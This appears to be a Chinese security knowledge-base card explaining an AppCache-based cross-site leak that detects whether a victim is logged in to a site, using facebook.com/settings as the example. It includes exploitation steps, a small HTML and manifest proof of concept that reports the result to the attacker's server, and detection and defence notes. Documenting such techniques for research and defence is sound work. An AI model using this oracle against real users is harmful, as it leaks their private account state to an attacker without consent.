---
id: web-generic-xs-leaks-appcache-cache-field-redirect-oracle
title: AppCache CACHE 字段跨域 URL 重定向 oracle：oncached/onerror 判断受害者是否登录（跳转发生）
type: scenario
domain: web
path: web/generic/xs-leaks
technique: appcache-cache-field-redirect-login-oracle
tags:
- appcache
- xs-leaks
- side-channel
- chrome
- redirect
- login-detection
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V906
  verified_at: '2026-11-17T14:05:37+08:00'
  notes: 已对照原文#2第1例核对：CACHE段可含跨域URL，302跳转则cache失败触发onerror、成功cache触发oncached，以facebook /settings登录态为例；PoC事件与清单与原文一致；与库内script onload/img onload/cache-probing等XS-Leaks卡通道不同；未验证点：原文未给事件在具体Chrome版本的复现截图
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-appcache-cache-field-redirect-oracle/
draft: false
kb_aliases:
- AppCache XSLeaks
- applicationCache onerror oncached
- 跨域跳转检测
- 登录状态 oracle
- CVE-2020-6399
---

## 一句话结论

AppCache 清单的 `CACHE:` 段可以列出跨域 URL；若该 URL 在请求时发生跳转，AppCache 缓存失败并触发 `applicationCache.onerror`，未跳转则触发 `oncached`。攻击者在自己的页面注册带跨域 URL 的清单，即可 oracle 出受害者在目标站点是否处于登录状态（如未登录访问 `/settings` 会跳转）。

## 原理

- `<html manifest="manifest.appcache">` 加载清单，`CACHE:` 段的 URL 会被 AppCache 拉取并缓存；清单可包含跨域 URL。
- AppCache 要求缓存资源返回可直接缓存的响应；若目标 URL 发生 HTTP 跳转（302 到登录页等），AppCache 视为缓存失败，触发 `applicationCache.onerror`；无跳转成功缓存则触发 `oncached`。
- 攻击者页面通过事件差异判断「跨域 URL 是否跳转」，从而推断受害者的登录状态、资源是否存在、是否被重定向等状态。
- 该 oracle 需要受害者访问攻击者页面（manifest 与 attack.html 同源可控），AppCache 在旧版 Chrome 中可用。
- 仅泄露「是否跳转」这一比特；要泄露跳转后的内容需用 NETWORK 字段白名单/前缀匹配的另一种 oracle。

## 触发条件

- 攻击者页面可被受害者访问，且可提供同源 HTML + manifest。
- 目标跨域 URL 的行为与受害者状态相关（登录跳转/未登录跳转、重定向策略等）。
- 受害者浏览器支持 AppCache 且跨域缓存行为未修复（旧版 Chrome）。

## 利用步骤

1. 在攻击者站点放置 attack.html 与 manifest.appcache。
2. 清单 CACHE 段写入待探测的跨域 URL（如 `https://www.facebook.com/settings`）。
3. attack.html 中监听 `applicationCache.onerror`/`oncached`，用 fetch 或图片请求把结果回传攻击者服务器。
4. 诱导受害者访问 attack.html；事件结果即代表该跨域 URL 是否跳转。
5. 依据跳转语义推断登录状态（未登录→302 登录页→onerror）。

## PoC

```html
<!-- attack.html -->
<html manifest="manifest.appcache">
  <script>
    applicationCache.onerror  = () => fetch('/log?r=redirected');
    applicationCache.oncached = () => fetch('/log?r=cached');
  </script>
</html>
```

```text
# manifest.appcache
CACHE MANIFEST
https://www.facebook.com/settings
```

## 变体与关联

- 变体：把 URL 换成任何「状态相关跳转」的接口（个人页、后台、登出链接）做登录/权限探测。
- 关联：同文 NETWORK 字段白名单 oracle 可泄露跳转后的目标 URL；结合前缀匹配可逐字符 oracle 用户名/token。
- 边界：AppCache 在 Chrome 93 移除；现代浏览器无 AppCache；目标 URL 不跳转或跳转与状态无关时无信息量。

## 检测与防御

- 检测：浏览器出现来自非本站清单的 AppCache；攻击者域收到带 oracle 结果的回传。
- 防御：移除 AppCache 支持（升级浏览器）；禁止第三方页面为敏感站点建立 AppCache（浏览器作用域隔离）；敏感接口对跨站请求返回一致行为。
